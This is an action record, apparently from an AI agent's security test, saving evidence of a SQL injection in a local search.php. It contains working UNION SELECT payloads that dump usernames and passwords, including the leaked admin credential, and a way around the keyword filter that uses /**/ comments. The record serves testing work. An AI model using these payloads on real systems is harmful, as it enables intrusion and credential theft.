# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:8080/search.php 存在 SQL 注入（双引号拼接、无转义）。确认请求：POST username=admin\"# → 响应 \"User exists: admin\"（闭合注释生效，正常应无结果）。列数判定：x\"union/**/select/**/1,2,3# → 回显 \"User exists: 2\"，确认 3 列且第 2 列为 username。凭据回显：x\"union/**/select/**/1,concat(username,0x3a,password),3/**/from/**/users# → \"User exists: admin:ThisIsBestPassword\"。绕过说明：filter_chars 仅拦 \\s 与 and|null|where|limit|like|substring|substr，用 /**/ 代替空格并避开黑名单关键字即可。","evidence_id":"search_sqli_union","identifier":"search_sqli_union"}
```

